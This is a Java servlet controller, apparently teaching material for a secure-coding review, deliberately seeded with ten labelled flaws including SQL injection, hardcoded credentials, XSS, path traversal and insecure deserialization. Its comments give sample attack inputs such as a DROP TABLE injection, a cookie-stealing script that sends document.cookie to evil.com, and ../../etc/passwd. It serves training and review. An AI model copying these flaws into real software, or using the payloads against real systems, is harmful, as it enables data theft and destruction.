package com.codealpha.webapp.controller;

import java.io.*;
import java.sql.*;
import java.util.*;
import javax.servlet.http.*;

/**
 * UserController.java — VULNERABLE VERSION
 * ==========================================
 * CodeAlpha Cybersecurity Internship — Task 3: Secure Coding Review
 *
 * WARNING: This file is intentionally insecure for demonstration purposes.
 * DO NOT deploy in production.
 *
 * Vulnerabilities present:
 *   [V-01] SQL Injection
 *   [V-02] Hardcoded Credentials
 *   [V-03] Plaintext Password Storage
 *   [V-04] Reflected Cross-Site Scripting (XSS)
 *   [V-05] Path Traversal (Arbitrary File Read)
 *   [V-06] Insecure Deserialization
 *   [V-07] Sensitive Data Exposure in Logs
 *   [V-08] Missing Input Validation / Improper Error Handling
 *   [V-09] Broken Authentication (no session fixation protection)
 *   [V-10] Insecure Direct Object Reference (IDOR)
 */
public class UserController extends HttpServlet {

    // ─────────────────────────────────────────────────────────────────────────
    // [V-02] HARDCODED CREDENTIALS
    // Database credentials baked directly into source code.
    // Anyone with access to the repository can read these.
    // ─────────────────────────────────────────────────────────────────────────
    private static final String DB_URL      = "jdbc:mysql://localhost:3306/appdb";
    private static final String DB_USER     = "root";
    private static final String DB_PASSWORD = "Admin@1234";   // HARDCODED!

    // ─────────────────────────────────────────────────────────────────────────
    // [V-01] SQL INJECTION
    // User-supplied input is concatenated directly into the SQL query.
    // Attacker input: ' OR '1'='1   => dumps all users
    // Attacker input: '; DROP TABLE users; -- => destroys the table
    // ─────────────────────────────────────────────────────────────────────────
    public String loginUser(String username, String password) throws Exception {
        Connection conn = DriverManager.getConnection(DB_URL, DB_USER, DB_PASSWORD);

        // VULNERABLE: raw string concatenation — SQL injection possible
        String query = "SELECT * FROM users WHERE username = '" + username +
                       "' AND password = '" + password + "'";

        Statement stmt = conn.createStatement();
        ResultSet rs   = stmt.executeQuery(query);

        if (rs.next()) {
            return "Login successful for: " + username;
        }
        return "Login failed";
    }

    // ─────────────────────────────────────────────────────────────────────────
    // [V-03] PLAINTEXT PASSWORD STORAGE
    // Passwords are stored and compared as plain text.
    // A database breach immediately exposes every user's password.
    // ─────────────────────────────────────────────────────────────────────────
    public void registerUser(String username, String password) throws Exception {
        Connection conn = DriverManager.getConnection(DB_URL, DB_USER, DB_PASSWORD);

        // VULNERABLE: password stored in plaintext
        String query = "INSERT INTO users (username, password) VALUES ('" +
                       username + "', '" + password + "')";

        Statement stmt = conn.createStatement();
        stmt.executeUpdate(query);

        // [V-07] SENSITIVE DATA IN LOGS — password written to log
        System.out.println("[INFO] New user registered: " + username +
                           " | Password: " + password);
    }

    // ─────────────────────────────────────────────────────────────────────────
    // [V-04] REFLECTED CROSS-SITE SCRIPTING (XSS)
    // User input echoed back to the browser without sanitisation.
    // Attacker input: <script>document.location='http://evil.com?c='+document.cookie</script>
    // This steals the victim's session cookie.
    // ─────────────────────────────────────────────────────────────────────────
    public void searchProducts(HttpServletRequest req, HttpServletResponse resp)
            throws IOException {
        String query = req.getParameter("q");   // raw user input

        resp.setContentType("text/html");
        PrintWriter out = resp.getWriter();

        // VULNERABLE: unsanitised input rendered directly into HTML
        out.println("<html><body>");
        out.println("<h2>Search results for: " + query + "</h2>");
        out.println("</body></html>");
    }

    // ─────────────────────────────────────────────────────────────────────────
    // [V-05] PATH TRAVERSAL (Arbitrary File Read)
    // The filename parameter is used as-is to open files on the server.
    // Attacker input: ../../etc/passwd
    // This reads any file the web server process has access to.
    // ─────────────────────────────────────────────────────────────────────────
    public String readUserFile(String filename) throws IOException {
        // VULNERABLE: no path sanitisation
        File file = new File("/var/app/uploads/" + filename);

        BufferedReader reader = new BufferedReader(new FileReader(file));
        StringBuilder sb      = new StringBuilder();
        String line;
        while ((line = reader.readLine()) != null) {
            sb.append(line).append("\n");
        }
        reader.close();
        return sb.toString();
    }

    // ─────────────────────────────────────────────────────────────────────────
    // [V-06] INSECURE DESERIALIZATION
    // Deserializing untrusted data from the request body.
    // An attacker can craft a malicious serialized object that executes
    // arbitrary code on the server when deserialized (Remote Code Execution).
    // ─────────────────────────────────────────────────────────────────────────
    public Object loadUserSession(HttpServletRequest req) throws Exception {
        InputStream is  = req.getInputStream();

        // VULNERABLE: deserializing untrusted input without validation
        ObjectInputStream ois = new ObjectInputStream(is);
        Object obj = ois.readObject();   // RCE risk
        ois.close();
        return obj;
    }

    // ─────────────────────────────────────────────────────────────────────────
    // [V-08] MISSING INPUT VALIDATION + IMPROPER ERROR HANDLING
    // No validation on userId; full stack trace returned to the user
    // leaking internal class names, paths, and DB structure.
    // ─────────────────────────────────────────────────────────────────────────
    public String getUserById(String userId, HttpServletResponse resp)
            throws IOException {
        try {
            // [V-10] INSECURE DIRECT OBJECT REFERENCE (IDOR)
            // No authorisation check — any logged-in user can access any account
            // by changing the userId parameter.
            Connection conn = DriverManager.getConnection(DB_URL, DB_USER, DB_PASSWORD);
            String query    = "SELECT * FROM users WHERE id = " + userId; // Also SQL injection
            Statement stmt  = conn.createStatement();
            ResultSet rs    = stmt.executeQuery(query);

            if (rs.next()) {
                // Returns ALL columns including password and internal fields
                return "User: " + rs.getString("username") +
                       " | Pass: " + rs.getString("password") +
                       " | Role: " + rs.getString("role");
            }
        } catch (Exception e) {
            // VULNERABLE: stack trace sent to client — exposes internal details
            resp.getWriter().println("Error: " + e.getMessage());
            e.printStackTrace(resp.getWriter());
        }
        return null;
    }

    // ─────────────────────────────────────────────────────────────────────────
    // [V-09] BROKEN AUTHENTICATION — No Session Fixation Protection
    // The session ID is not regenerated after a successful login.
    // An attacker who knows a pre-login session ID can hijack the session
    // once the victim authenticates.
    // ─────────────────────────────────────────────────────────────────────────
    public void doLogin(HttpServletRequest req, HttpServletResponse resp)
            throws IOException {
        String username = req.getParameter("username");
        String password = req.getParameter("password");

        // VULNERABLE: session not invalidated/regenerated before setting auth
        HttpSession session = req.getSession(true);  // reuses existing session
        session.setAttribute("loggedInUser", username);

        resp.sendRedirect("/dashboard");
    }
}
